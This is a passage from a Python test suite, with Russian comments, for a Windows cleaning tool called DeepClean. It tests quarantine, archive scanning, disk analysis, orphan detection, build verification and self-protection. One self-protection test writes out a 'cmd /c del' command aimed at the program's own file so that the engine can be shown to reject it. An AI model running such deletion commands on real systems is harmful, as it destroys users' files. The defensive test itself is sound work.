        from modules import netanalysis as na
        if not na.NT:
            assert na.collect_connections(app) == []
        out = na.scan_net_analysis(app)
        assert isinstance(out, list)
        if not na.NT:
            assert out == []
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_appanalysis_scan_non_nt():
    """Проверка анализа приложений: scan_app_analysis (герметично, v3.8.1).

    Раньше на Windows сканер инвентаризировал бы РЕАЛЬНЫЕ Program Files
    (минуты работы на живой машине); теперь корни экспандера подменяются
    временным «Program Files» с одним приложением. Результат — список;
    на не-Windows список пуст.
    """
    tmp = tempfile.mkdtemp(prefix='dc_app_')
    try:
        app = make_app(tmp)
        from modules import appanalysis as aa
        pf = os.path.join(tmp, 'Program Files')
        appdir = os.path.join(pf, 'FakeTool')
        os.makedirs(os.path.join(appdir, 'cache'), exist_ok=True)
        with open(os.path.join(appdir, 'FakeTool.exe'), 'wb') as f:
            f.write(b'MZ' + b'\x00' * 64)
        with open(os.path.join(appdir, 'cache', 'blob.bin'), 'wb') as f:
            f.write(b'C' * 4096)
        app.expander._cache = {'env': {'PROGRAMFILES': pf, 'PROGRAMFILES(X86)': pf,
                                       'PROGRAMW6432': pf, 'PROGRAMDATA': pf},
                               'drives': [], 'profiles': [], 'temp': [], 'appdata': [],
                               'roaming': [], 'locallow': [], 'program': [pf],
                               'recycle': [], 'games': [], 'msocache': [],
                               'users_roots': [], 'known': []}
        out = aa.scan_app_analysis(app)
        assert isinstance(out, list)
        if not aa.NT:
            assert out == []
        else:
            assert out, [f.kind for f in out]  # сводка по фикстурному приложению
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_search_export_json():
    """Проверка экспорта результатов поиска: search.export_json (герметично).

    Поиск по категории 'temp' идёт по подменённой системе (v3.8.1: раньше
    на Windows сканировал бы живые каталоги и реестр); JSON-файл создаётся
    и содержит ключи categories и scanned_mods.
    """
    from core import search
    tmp = tempfile.mkdtemp(prefix='dc_json_')
    try:
        app = make_app(tmp)
        with _fake_system(app):
            result = search.run_search(app, 'temp')
        path = os.path.join(tmp, 'search.json')
        search.export_json(result, path)
        import json
        with open(path, encoding='utf-8') as f:
            data = json.load(f)
        assert 'categories' in data and 'scanned_mods' in data
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_memory_vault_roundtrip():
    """Проверка RAM-карантина: MemoryVault (zero-trace).

    Файл исчезает, на диске не появляется ничего; restore возвращает
    содержимое 'MZ...' по исходному и альтернативному пути, повторный
    restore невозможен, dispose очищает хранилище.
    """
    # zero-trace: карантин живёт в RAM, файл не остаётся нигде
    tmp = tempfile.mkdtemp(prefix='dc_mvault_')
    try:
        from core.quarantine import MemoryVault
        vault = MemoryVault()
        src = os.path.join(tmp, 'pup.exe')
        with open(src, 'wb') as f:
            f.write(b'MZ' + os.urandom(2048))
        rec = vault.quarantine(src)
        assert rec and not os.path.exists(src)
        assert os.listdir(tmp) == []  # на диске не появилось ничего
        assert vault.restore(rec['qid']) and os.path.isfile(src)
        with open(src, 'rb') as f:
            assert f.read(2) == b'MZ'
        assert not vault.restore(rec['qid'])
        vault.quarantine(src)
        alt = os.path.join(tmp, 'restored_alt.exe')
        assert vault.restore(vault.items_meta()[0]['qid'], alt) and os.path.isfile(alt)
        vault.dispose()
        assert vault.items_meta() == []
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_memory_vault_purge_and_backup():
    """Проверка очистки RAM-карантина и бэкапов сессии.

    purge(older_days=0) удаляет один объект с освобождением не менее
    4 байт; RAM-бэкап remember_backup/restore_backup возвращает данные
    и None для чужого ключа.
    """
    tmp = tempfile.mkdtemp(prefix='dc_mvault2_')
    try:
        from core.quarantine import MemoryVault
        vault = MemoryVault()
        src = os.path.join(tmp, 'f.exe')
        with open(src, 'wb') as f:
            f.write(b'MZ123')
        assert vault.quarantine(src)
        n, freed = vault.purge(older_days=0)
        assert n == 1 and freed >= 4
        # RAM-бэкапы сессии
        app = AppCore(silent=True, progress=NullProgress(), admin=False)
        key = app.remember_backup('hosts', b'orig', name='x')
        assert app.restore_backup(key) == b'orig'
        assert app.restore_backup('missing') is None
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_selftrace_module():
    """Проверка собственных следов M82: selftrace.scan_self_trace.

    На чистой системе есть self_ok (или иные находки); при найденном
    остатке старой версии DeepClean выдаётся self_dir с delete, движок
    удаляет каталог, session_scrub ничего не пишет на диск.
    """
    # M82: на чистой системе — self_ok; на "остатке старой версии" — self_dir
    from core import zerotrace
    from modules import selftrace
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    out = selftrace.scan_self_trace(app)
    kinds = {f.kind for f in out}
    assert 'self_ok' in kinds or kinds
    tmp = tempfile.mkdtemp(prefix='dc_st_')
    try:
        fake = os.path.join(tmp, 'DeepClean')
        os.makedirs(os.path.join(fake, 'quarantine'), exist_ok=True)
        with open(os.path.join(fake, 'settings.json'), 'w') as f:
            f.write('{}')
        orig_roots = zerotrace.legacy_roots
        zerotrace.legacy_roots = lambda: [fake]
        try:
            out = selftrace.scan_self_trace(app)
            dirs = [f for f in out if f.kind == 'self_dir']
            assert len(dirs) == 1 and dirs[0].target == fake
            assert dirs[0].action == 'delete'
            # чистка через движок
            app.begin_run('selftrace')
            st = app.engine.execute(dirs[0])
            assert st['status'] == 'done' and not os.path.exists(fake)
        finally:
            zerotrace.legacy_roots = orig_roots
        # выход-скраб не падает и ничего не пишет
        notes = zerotrace.session_scrub(app)
        assert isinstance(notes, list)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_archscan_module():
    """Проверка интроспекции архивов M83: archscan.scan_archives.

    Без распаковки находятся мусор old~ (arch_junk), вложенный
    inner.zip (arch_nested), битый zip (arch_corrupt) и статистика
    (arch_stat); все находки — только отчётные, ничего не трогается.
    """
    # M83: интроспекция zip/tar без распаковки на диск
    import tarfile
    import zipfile
    from modules import archscan
    tmp = tempfile.mkdtemp(prefix='dc_arch_')
    try:
        zpath = os.path.join(tmp, 'bundle.zip')
        with zipfile.ZipFile(zpath, 'w') as z:
            z.writestr('app/keep.txt', 'ok')
            z.writestr('app/old~', 'junk')
            z.writestr('app/inner.zip', 'nested')
        tpath = os.path.join(tmp, 'data.tar.gz')
        with tarfile.open(tpath, 'w:gz') as t:
            import io
            data = b'x' * 100
            info = tarfile.TarInfo('app/keep.txt')
            info.size = len(data)
            t.addfile(info, io.BytesIO(data))
        bad = os.path.join(tmp, 'broken.zip')
        with open(bad, 'wb') as f:
            f.write(b'not a zip at all')
        app = AppCore(silent=True, progress=NullProgress(), admin=False)
        app.begin_run('L1')
        orig_roots = archscan._scan_roots
        archscan._scan_roots = lambda: [tmp]
        try:
            out = archscan.scan_archives(app)
        finally:
            archscan._scan_roots = orig_roots
        kinds = {f.kind for f in out}
        assert 'arch_junk' in kinds, kinds      # old~ внутри zip
        assert 'arch_nested' in kinds, kinds    # inner.zip внутри zip
        assert 'arch_corrupt' in kinds, kinds   # битый zip
        assert 'arch_stat' in kinds, kinds
        assert all(f.action == 'report' for f in out)  # только отчёт, ничего не трогаем
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_zerotrace_restore_point_default_off():
    """Проверка отключённой точки восстановления: AppCore (zero-trace).

    want_restore_point по умолчанию False и preflight возвращает None;
    даже с включённым флагом на не-Windows без прав — снова None.
    """
    # zero-trace: точка восстановления по умолчанию НЕ создаётся
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    assert app.want_restore_point is False
    assert app.preflight_restore_point([]) is None
    app.want_restore_point = True
    # на не-Windows и без прав всё равно None (безопасно)
    assert app.preflight_restore_point([]) is None


@test
def t_diskan_map_folders_and_top():
    """Карта папок и топ папок (v3.5): точность размеров и классификация мусора.

    Строит дерево (приложение с кэшем/логами + игры + дубли SteamLibrary),
    запускает diskan.top_folders и проверяет: суммарный размер, размер
    родителя = сумма детей, категории junk, долю %Занят и порядок убывания.
    """
    from core import diskan as dk
    tmp = tempfile.mkdtemp(prefix='dc_map_')
    try:
        big = os.path.join(tmp, 'BigApp')
        os.makedirs(os.path.join(big, 'cache'), exist_ok=True)
        os.makedirs(os.path.join(big, 'logs'), exist_ok=True)
        with open(os.path.join(big, 'cache', 'blob.bin'), 'wb') as f:
            f.write(b'B' * (3 * 2**20))
        with open(os.path.join(big, 'logs', 'run.log'), 'wb') as f:
            f.write(b'L' * 1024)
        with open(os.path.join(big, 'app.exe'), 'wb') as f:
            f.write(b'A' * (2 * 2**20))
        games = os.path.join(tmp, 'Games')
        os.makedirs(os.path.join(games, 'Shooter'), exist_ok=True)
        with open(os.path.join(games, 'Shooter', 'data.pak'), 'wb') as f:
            f.write(b'G' * 1024)
        res = dk.top_folders(tmp, top_n=10, max_depth=2, deadline_sec=30, workers=2,
                             disk_used=10 * 2**20)
        assert res['total'] == 3 * 2**20 + 1024 + 2 * 2**20 + 1024, res['total']
        assert res['items'], 'папки не найдены'
        assert res['items'][0]['path'] == big  # самая тяжёлая — первая
        assert res['items'][0]['size'] == 3 * 2**20 + 1024 + 2 * 2**20
        assert res['items'][0]['junk']['cache'] == 3 * 2**20
        assert res['items'][0]['junk']['logs'] == 1024
        assert res['items'][0]['pct_used'] > 0
        names = {i['name'] for i in res['items']}
        assert {'BigApp', 'cache', 'logs', 'Games', 'Shooter'} <= names, names
        # Глубина и защита системных каталогов размечены
        assert all('depth' in i and 'protected' in i for i in res['items'])
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskan_compare_folders():
    """Сравнение папок (v3.5): размер, разница, уникальные записи.

    Две папки с частично пересекающимся содержимым: сравнение обязано
    показать корректные размеры, разницу и записи только в A / только в B.
    """
    from core import diskan as dk
    tmp = tempfile.mkdtemp(prefix='dc_cmp_')
    try:
        a = os.path.join(tmp, 'A')
        b = os.path.join(tmp, 'B')
        os.makedirs(os.path.join(a, 'common'), exist_ok=True)
        os.makedirs(os.path.join(a, 'only_a'), exist_ok=True)
        os.makedirs(os.path.join(b, 'common'), exist_ok=True)
        os.makedirs(os.path.join(b, 'only_b'), exist_ok=True)
        with open(os.path.join(a, 'common', 'x.bin'), 'wb') as f:
            f.write(b'X' * 4096)
        with open(os.path.join(a, 'only_a', 'y.bin'), 'wb') as f:
            f.write(b'Y' * 2048)
        with open(os.path.join(b, 'common', 'x.bin'), 'wb') as f:
            f.write(b'X' * 1024)
        with open(os.path.join(b, 'only_b', 'z.bin'), 'wb') as f:
            f.write(b'Z' * 512)
        cmp = dk.compare_folders(a, b, deadline_sec=20)
        assert cmp is not None
        assert cmp['a']['size'] == 4096 + 2048
        assert cmp['b']['size'] == 1024 + 512
        assert cmp['diff'] == 4096 + 2048 - 1024 - 512
        assert 'only_a' in cmp['only_a'] and 'only_b' not in cmp['only_a']
        assert 'only_b' in cmp['only_b']
        assert 'common' in cmp['common']
        # Несуществующие пути — None, а не исключение
        assert dk.compare_folders(os.path.join(tmp, 'nope1'), os.path.join(tmp, 'nope2')) is None
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_diskan_find_disk_problems():
    """Выявление проблем диска (v3.5): аномалии, мусор, дубли, корзина.

    Кормит find_disk_problems подготовленным списком: гигант с кэшем,
    залежавшаяся папка, корзина и одноимённые дубли — проверяются kinds.
    """
    from core import diskan as dk
    old = time.time() - 400 * 86400
    items = [
        {'path': 'C:\\Users', 'name': 'Users', 'depth': 1, 'size': 60 * 2**30,
         'files': 1, 'dirs': 1, 'newest': time.time(), 'junk': {'cache': 0}},
        {'path': 'C:\\BigGame\\cache', 'name': 'cache', 'depth': 2, 'size': 2**31,
         'files': 1, 'dirs': 0, 'newest': time.time(),
         'junk': {'cache': 700 * 2**20, 'temp': 0}},
        {'path': 'C:\\Old', 'name': 'Old', 'depth': 1, 'size': 5 * 2**30,
         'files': 1, 'dirs': 0, 'newest': old, 'junk': {'cache': 0}},
        {'path': 'C:\\$Recycle.Bin', 'name': '$Recycle.Bin', 'depth': 1, 'size': 2**30,
         'files': 1, 'dirs': 0, 'newest': time.time(), 'junk': {'cache': 0}},
        {'path': 'C:\\Lib\\SteamLibrary', 'name': 'SteamLibrary', 'depth': 2,
         'size': 600 * 2**20, 'files': 1, 'dirs': 0, 'newest': time.time(), 'junk': {'cache': 0}},
        {'path': 'C:\\Games\\SteamLibrary', 'name': 'SteamLibrary', 'depth': 2,
         'size': 600 * 2**20, 'files': 1, 'dirs': 0, 'newest': time.time(), 'junk': {'cache': 0}},
    ]
    # v3.8.13: дубликаты стали умными — имя + совпадающее содержимое;
    # name_probe подменяет чтение реальных папок в тесте.
    _steam_probe = lambda p: ['steam.exe', 'steamapps', 'userdata'] \
        if 'steamlibrary' in str(p).lower() else []
    kinds = {p['kind'] for p in dk.find_disk_problems(items, disk_used=100 * 2**30,
                                                      name_probe=_steam_probe)}

    assert 'anomaly' in kinds, kinds        # 60% занятого места
    assert 'junk_heavy' in kinds, kinds     # 700 МБ кэша
    assert 'stale' in kinds, kinds          # без изменений 400 дней
    assert 'recycle' in kinds, kinds        # корзина
    assert 'dup_name' in kinds, kinds       # два SteamLibrary по 600 МБ
    # Пустой список — нет проблем и исключений
    assert dk.find_disk_problems([], disk_used=2**40) == []


@test
def t_app_execute_isolation():
    """Изоляция сбоев очистки (v3.5): упавший модуль НЕ прерывает остальные.

    Первый модуль ломает сам цикл execute (нет поля key → KeyError),
    второй бросает исключение в clean-колбэке (изолируется уровнем ниже),
    третий — обычные находки. Прогон обязан дойти до конца: все три модуля
    в результатах, сбойные с failed=1, рабочий — без ошибок.
    """
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    app.begin_run('test')
    # Нет 'key': findings_map.get(mod['key']) бросает KeyError в самом цикле execute.
    broken_loop = {'id': 'T01', 'name': 'Бум', 'admin': False, 'risk': 'low', 'clean': None}
    # clean бросает: изолируется внутри run_module_clean (failed=1, без fatal).
    bad_clean = {'id': 'T02', 'key': 'T02', 'name': 'Ошибочный', 'admin': False, 'risk': 'low',
                 'clean': lambda a, fs_: (_ for _ in ()).throw(RuntimeError('сбой clean'))}
    ok_mod = {'id': 'T03', 'key': 'T03', 'name': 'Ок', 'admin': False, 'risk': 'low', 'clean': None}
    fmap = {'T02': [Finding(module='T02', kind='file', target='y', action='delete')],
            'T03': [Finding(module='T03', kind='file', target='z', action='delete')]}
    fatals = []

    def on_fatal(msg):
        """Собрать сообщения о критических ошибках для проверки.

        Список нужен, чтобы убедиться: сбой T01 попал в отчёт, а не потерялся.
        """
        fatals.append(msg)

    app.dry_run = True  # ничего не удаляем: проверяем только изоляцию
    results, _freed = app.execute([broken_loop, bad_clean, ok_mod], fmap, on_fatal=on_fatal)
    mods_done = [r.module for r in results]
    # v3.4 останавливался на первом сбое; v3.5 обязан пройти все модули.
    assert len(results) == 3, f'прогон остановился: обработано {mods_done}'
    assert 'T03' in mods_done, mods_done
    by_mod = {r.module: r for r in results}
    assert by_mod['T01'].failed == 1 and by_mod['T01'].errors
    assert by_mod['T02'].failed == 1 and by_mod['T02'].errors
    assert by_mod['T03'].failed == 0, by_mod['T03'].errors
    assert any('T01' in f for f in fatals), fatals


@test
def t_brain_problems_and_history():
    """Мозг v3.5: точные проблемы по находкам и история прогонов сессии.

    problems() выделяет крупнейшие находки и упавшие модули; note_run/
    history_report накапливают историю в RAM (app.run_history) для
    сравнения «до/после» между прогонами одной сессии.
    """
    from core.brain import Brain
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    brain = Brain(app, level=2)
    fmap = {'M01': [Finding(module='M01', kind='dir', target='C:\\Temp\\big', size=600 * 2**20,
                            action='delete', detail='крупный temp')],
            'M03': [Finding(module='M03', kind='dir', target='C:\\$Recycle.Bin', size=300 * 2**20,
                            action='delete')]}
    problems = brain.problems(fmap, errors={'M12': 'PermissionError: доступ запрещён'})
    kinds = {p['kind'] for p in problems}
    assert 'big' in kinds, kinds                    # temp 600 МБ
    assert 'module_sum' in kinds, kinds             # корзина 300 МБ
    assert 'module_error' in kinds, kinds           # M12 упал
    assert any('C:\\Temp\\big' in p['text'] for p in problems)
    # История: два прогона — сравнение доступно
    assert brain.note_run(10, 1024, 5.0, 0) == 1
    assert brain.note_run(4, 4096, 3.0, 1) == 2
    assert len(app.run_history) == 2
    assert app.run_history[1]['freed'] == 4096
    # decide() с битой находкой не падает: уходит в report
    class Bad:
        """Находка-заглушка, чей extra ломает взвешивание (изоляция decide).

        Свойство extra бросает исключение: decide обязан отправить её в report.
        """
        module, kind, target, action = 'M01', 'file', 'x', 'delete'
        size = None

        @property
        def extra(self):
            """Бросает исключение — weigh обязан изолировать.

            Реальные Finding так себя не ведут; это краевой тест защиты.
            """
            raise RuntimeError('битая находка')
    plan = brain.decide({'M01': [Bad()]})
    assert len(plan['report']['M01']) == 1, 'битая находка должна уйти в report'


def _fake_orphan_idx():
    """Собрать тестовый индекс живого ПО для проверок сопоставления M84.

    Имитирует вывод orphans.installed_index на машине с типичным набором:
    Chrome, Telegram, установленный «OldApp» и системный белый список.
    Возвращает словарь той же структуры, что и реальный индекс.
    """
    from modules import orphans
    names = ['Google Chrome', 'Google LLC', 'Telegram Desktop', 'OldApp 2.1',
             'OldApp', 'Some Publisher Inc.', 'chrome.exe', 'telegram', 'WinRAR']
    idx = {'exact': {}, 'token_count': {}, 'distinctive': set(), 'count': 0}
    for n in names:
        nn = orphans.normalize_name(n)
        idx['exact'][nn] = n
        idx['count'] += 1
        for t in orphans.name_tokens(n):
            idx['token_count'][t] = idx['token_count'].get(t, 0) + 1
    idx['distinctive'] = orphans._distinctive_tokens(idx['token_count'])
    return idx


@test
def t_orphans_match_live_positive():
    """M84: каталоги живых приложений распознаются и не попадают в остатки.

    Точные имена, подстроки и токены установленных продуктов должны
    давать match_live=True — защита от удаления живых программ.
    """
    from modules import orphans
    idx = _fake_orphan_idx()
    assert orphans.match_live('Google Chrome', idx)[0]
    assert orphans.match_live('GoogleChrome', idx)[0]               # без пробела
    assert orphans.match_live('Telegram Desktop', idx)[0]
    assert orphans.match_live('OldApp', idx)[0]                     # установлено
    assert orphans.match_live('OldApp Data Folder', idx)[0]         # подстрока
    assert orphans.match_live('WinRAR', idx)[0]


@test
def t_orphans_match_live_negative():
    """M84: настоящие остатки не совпадают ни с чем живым.

    Каталоги удалённых продуктов обязаны давать match_live=False —
    только они попадают в список «удаляемых без последствий».
    """
    from modules import orphans
    idx = _fake_orphan_idx()
    assert not orphans.match_live('TotalConverter Pro', idx)[0]
    assert not orphans.match_live('SuperGameLauncher', idx)[0]
    assert not orphans.match_live('LeftoverThing', idx)[0]


@test
def t_orphans_keep_and_guid():
    """M84: белый список и GUID-имена никогда не считаются остатками.

    «Package Cache», Microsoft, Steam, GUID-каталоги и 32-символьные
    HEX-имена должны либо пропускаться, либо считаться живыми.
    """
    from modules import orphans
    idx = _fake_orphan_idx()
    assert orphans.normalize_name('Package Cache') in orphans.ORPHAN_KEEP
    assert orphans.normalize_name('Microsoft') in orphans.ORPHAN_KEEP
    assert orphans.normalize_name('Steam') in orphans.ORPHAN_KEEP
    assert orphans._GUID_RE.match('{B2F4C3A1-1111-2222-3333-444455556666}')
    live, _ = orphans.match_live('{B2F4C3A1-1111-2222-3333-444455556666}', idx)
    assert live  # GUID-имена не бывают остатками приложений
    live, _ = orphans.match_live('0123456789abcdef0123456789abcdef', idx)
    assert live  # HEX32 тоже служебные


@test
def t_orphans_safe_to_execute():
    """M84: второй рубеж защиты перед авто-удалением.

    Разрешены только: каталоги внутри корней остатков, ключи реестра
    строго HKLM\\SOFTWARE\\<имя> / HKCU\\Software\\<имя> вне системного
    белого списка и .lnk-файлы. Всё прочее отклоняется.
    """
    import tempfile as _tf
    from modules import orphans
    from core.model import Finding
    with _tf.TemporaryDirectory() as tmp:
        root = os.path.join(tmp, 'ProgramDataX')
        os.makedirs(root, exist_ok=True)
        cand = os.path.join(root, 'SomeLeftover')
        os.makedirs(cand, exist_ok=True)
        app = AppCore(silent=True, progress=NullProgress(), admin=False)
        app.expander._cache = {'env': {'PROGRAMDATA': root}, 'drives': [], 'profiles': [],
                               'temp': [], 'appdata': [], 'locallow': [], 'roaming': [],
                               'program': [], 'recycle': [], 'games': [], 'msocache': [],
                               'users_roots': [], 'known': []}
        ok, why = orphans._safe_to_execute(app, Finding(module='M84', kind='dir', target=cand))
        assert ok, why
        ok, _why = orphans._safe_to_execute(app, Finding(module='M84', kind='dir', target='C:\\Windows\\SomeDir'))
        assert not ok
        ok, _why = orphans._safe_to_execute(
            app, Finding(module='M84', kind='reg_key', target='HKCU\\Software\\SomeLeftover'))
        assert ok
        ok, _why = orphans._safe_to_execute(
            app, Finding(module='M84', kind='reg_key', target='HKCU\\Software\\Microsoft\\Evil'))
        assert not ok
        ok, _why = orphans._safe_to_execute(
            app, Finding(module='M84', kind='reg_key', target='HKLM\\SOFTWARE\\Classes\\Evil'))
        assert not ok
        ok, _why = orphans._safe_to_execute(app, Finding(module='M84', kind='file',
                                                         target=os.path.join(cand, 'x.lnk')))
        assert ok
        ok, _why = orphans._safe_to_execute(app, Finding(module='M84', kind='file',
                                                         target=os.path.join(cand, 'x.exe')))
        assert not ok


@test
def t_orphans_registry_module_shape():
    """M84: регистрация в реестре модулей и границы уровня.

    Модуль должен быть M84 уровня 3 с высоким риском: в автопилоте L3
    его находки идут в групповое подтверждение, а не в тихую очистку.
    """
    m = get_mod('M84')
    assert m is not None
    assert m['level'] == 3
    assert m['risk'] == 'high'
    assert m['admin'] is True
    assert m['key'] in {x['key'] for x in by_level(3)}
    assert m['key'] not in {x['key'] for x in by_level(2)}
    assert callable(m['scan'])


@test
def t_build_protected_manifest_logic():
    """Конвейер сборки BUILD.py: стайдинг, манифест и верификация (логика).

    make_stage копирует только рантайм (DeepClean.py + core/ + modules/,
    без tools/tests/native/BUILD.py); контейнер данных строится ДО
    finalize — ровно как в main() конвейера, поэтому попадает и в манифест
    SHA256SUMS.json, и в ZIP-пакет, и в проверку целостности; finalize
    пишет манифест с '/', как ожидает integrity.verify_root; верификация
    продукта расшифровывает контейнер ТЕМ ЖЕ секретом, которым он зашифрован
    (v3.8.4: включая --payload-secret random — раньше браковала свою же
    сборку «целостность контейнера нарушена»), и ловит битый контейнер.
    Nuitka/Cython-этапы здесь не выполняются (только Windows) — проверяется
    кроссплатформенная логика конвейера.
    """
    import importlib.util as _u
    spec = _u.spec_from_file_location('BUILD_orchestrator', os.path.join(HERE, 'BUILD.py'))
    bp = _u.module_from_spec(spec)
    spec.loader.exec_module(bp)
    bp.ROOT = HERE
    bp.STAGE = os.path.join(HERE, 'build_stage_test')
    bp.DIST = os.path.join(HERE, 'dist_protected_test')
    try:
        shutil.rmtree(bp.STAGE, ignore_errors=True)
        shutil.rmtree(bp.DIST, ignore_errors=True)
        n = bp.make_stage()
        assert n > 40, f'в стайдинг должно попасть 40+ модулей, попало {n}'
        assert os.path.isfile(os.path.join(bp.STAGE, 'DeepClean.py'))
        assert os.path.isfile(os.path.join(bp.STAGE, 'core', 'brain.py'))
        assert os.path.isfile(os.path.join(bp.STAGE, 'modules', 'orphans.py'))
        assert not os.path.exists(os.path.join(bp.STAGE, 'tools'))
        assert not os.path.exists(os.path.join(bp.STAGE, 'tests'))
        assert not os.path.exists(os.path.join(bp.STAGE, 'BUILD.py'))
        # Имитация результата Nuitka (v3.8.8): exe + рантайм CPython;
        # .pyd в продукте БОЛЬШЕ НЕТ (dist-аудит верификации их бракует —
        # «легко достающиеся файлы» устранены, весь код — в exe).
        dist_dir = os.path.join(bp.DIST, 'DeepClean')
        os.makedirs(dist_dir, exist_ok=True)
        exe = os.path.join(dist_dir, 'DeepClean.exe')
        with open(exe, 'wb') as fh:
            fh.write(b'MZ' + os.urandom(600000))
        with open(os.path.join(dist_dir, 'python313.dll'), 'wb') as fh:
            fh.write(b'MZ' + os.urandom(64))
        # Контейнер ДО finalize — как в реальном main(): контейнер обязан
        # попасть в манифест, в ZIP и в проверку целостности.
        class _A:
            payload_secret = ''
        payload_file = bp.build_payload(_A(), dist_dir)
        assert os.path.isfile(payload_file)
        zip_path = bp.finalize(dist_dir, exe)
        assert os.path.isfile(zip_path)
        from core import integrity
        ok, bad = integrity.verify_root(dist_dir)
        assert ok == 3 and not bad, (ok, bad)
        manifest = json.loads(io.open(os.path.join(dist_dir, 'SHA256SUMS.json'), encoding='utf-8').read())
        keys = list(manifest)
        assert 'DeepClean.exe' in keys and 'python313.dll' in keys, keys
        assert bp.PAYLOAD_NAME in keys, 'контейнер данных не попал в манифест'
        assert all('\\' not in k for k in keys), 'разделители манифеста — только "/"'
        sys.path.insert(0, HERE)
        from core import payload as _pl
        res = _pl.load_payload(base=dist_dir)
        assert res['ok'] and res['present'], res
        assert res['data']['version'] == bp.VERSION
        # Регрессия v3.8.4 (--payload-secret random): верификация обязана
        # расшифровать контейнер СГЕНЕРИРОВАННЫМ секретом и НЕ браковать
        # собственную сборку (раньше — «целостность контейнера нарушена»).
        class _R:
            payload_secret = 'random'
        bp._PAYLOAD_SECRET['value'] = ''   # свежая сборка: секрета ещё нет
        assert bp.build_payload(_R(), dist_dir)
        assert bp._PAYLOAD_SECRET['value'] and bp._PAYLOAD_SECRET['value'] != 'random'
        bp.finalize(dist_dir, exe)         # манифест поверх нового контейнера
        assert bp.verify_product(_R(), dist_dir, exe) is True, \
            'верификация забраковала собственную сборку с random-секретом'
        res2 = _pl.load_payload(base=dist_dir, secret=bp._PAYLOAD_SECRET['value'])
        assert res2['ok'] and res2['present'], res2
        # v3.8.8 dist-аudit: .pyd без --with-cython бракует сборку — читаемых
        # файлов кода в продукте не бывает; python313.dll (рантайм CPython)
        # при этом браком НЕ является (это не наш код).
        os.makedirs(os.path.join(dist_dir, 'core'), exist_ok=True)
        with open(os.path.join(dist_dir, 'core', 'brain.pyd'), 'wb') as fh:
            fh.write(b'MZ' + os.urandom(64))
        try:
            bp.verify_product(_R(), dist_dir, exe)
            raise AssertionError('dist-аудит не заметил .pyd в дистрибутиве')
        except SystemExit:
            pass  # брак .pyd — ожидаемое поведение верификации
        os.remove(os.path.join(dist_dir, 'core', 'brain.pyd'))
        # Подмена контейнера обязана ловиться верификацией продукта.
        blob = bytearray(io.open(payload_file, 'rb').read())
        blob[-1] ^= 0xFF
        io.open(payload_file, 'wb').write(bytes(blob))
        try:
            bp.verify_product(_R(), dist_dir, exe)
            raise AssertionError('верификация не заметила битый контейнер')
        except SystemExit:
            pass  # die() при браке — ожидаемое поведение конвейера
    finally:
        shutil.rmtree(bp.STAGE, ignore_errors=True)
        shutil.rmtree(bp.DIST, ignore_errors=True)


@test
def t_diag_flow_isolation():
    """Изоляция пунктов диагностики (v3.5): ошибка пункта не роняет меню.

    _run_flow_safe возвращает None и печатает сообщение вместо падения;
    KeyboardInterrupt трактуется как возврат в меню, а не исключение.
    """
    from core.diag import _run_flow_safe
    def broken(app):
        """Пункт, который всегда падает: имитация сбоя.

        Обёртка обязана изолировать исключение и вернуть None.
        """
        raise OSError('диск отвалился')
    def interrupted(app):
        """Пункт, который прерывают Ctrl+C: имитация отмены.

        Прерывание — это возврат в меню, а не исключение наружу.
        """
        raise KeyboardInterrupt()
    app = AppCore(silent=True, progress=NullProgress(), admin=False)
    assert _run_flow_safe(broken, app) is None        # исключение изолировано
    assert _run_flow_safe(interrupted, app) is None   # прерывание — возврат в меню
    def fine(app):
        """Рабочий пункт диагностики.

        Обёртка обязана прозрачно вернуть его результат.
        """
        return 'ok'
    assert _run_flow_safe(fine, app) == 'ok'



# ─── Тесты v3.7: самозащита, гибернация, онлайн-угрозы, параллельная очистка ──

@test
def t_selfguard_paths_and_entries():
    """Проверка ядра самозащиты: core.selfguard (v3.7).

    Абсолютный путь внутри папки программы признаётся «собой»; относительные
    имена (аргументы команд) и внешние пути — нет; имена задач/служб с
    маркером deepclean относятся к самой программе.
    """
    from core import selfguard
    inside = os.path.join(selfguard.program_dir(), 'DeepClean.py')
    assert selfguard.is_self_path(inside)
    assert selfguard.is_self_path(selfguard.program_dir())
    assert not selfguard.is_self_path('print(1)')
    assert not selfguard.is_self_path('python3')
    assert not selfguard.is_self_path(os.path.join(tempfile.gettempdir(), 'x', 'DeepClean.py'))
    assert selfguard.is_self_entry('DeepClean weekly')
    assert selfguard.is_self_entry('deepclean-очистка')
    assert not selfguard.is_self_entry('Другая задача')
    assert 'собственная папка' in selfguard.describe()


@test
def t_selfguard_engine_shield():
    """Щит движка: Engine.execute не трогает файлы самой программы (v3.7).

    Инцидент v3.6: M82 удалил исходники DeepClean. Теперь delete по пути
    внутри собственной папки отклоняется статусом 'self-protected' ДО
    любых файловых операций — даже в dry-run и от любого модуля.
    """
    from core import selfguard
    tmp = tempfile.mkdtemp(prefix='dc_sg_')
    try:
        app = make_app(tmp, dry=False)
        victim = os.path.join(selfguard.program_dir(), 'DeepClean.py')
        before = os.path.isfile(victim)
        f = Finding(module='M82', kind='self_dir', target=victim, action='delete')
        st = app.engine.execute(f)
        assert st.get('status') == 'self-protected', st
        assert 'самозащита' in st.get('info', '')
        assert os.path.isfile(victim) == before  # файл не тронут
        # exec-команда, ссылающаяся на собственные файлы, тоже отклоняется.
        f2 = Finding(module='M25', kind='net', target='test', action='exec',
                     extra={'cmd': ['cmd', '/c', 'del', victim], 'timeout': 5})
        st2 = app.engine.execute(f2)
        assert st2.get('status') == 'self-protected', st2
        assert os.path.isfile(victim) == before
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_selfguard_zerotrace_excludes_self():
    """M82 не предлагает к удалению собственные исходники (v3.7).

    Файлы с 'deepclean' в имени, но НЕ ярлыки, не становятся находками;
    ярлык старой сборки (мёртвая цель) находится и удаляется свободно.
    """
    from core import zerotrace
    tmp = tempfile.mkdtemp(prefix='dc_zt_')
    try:
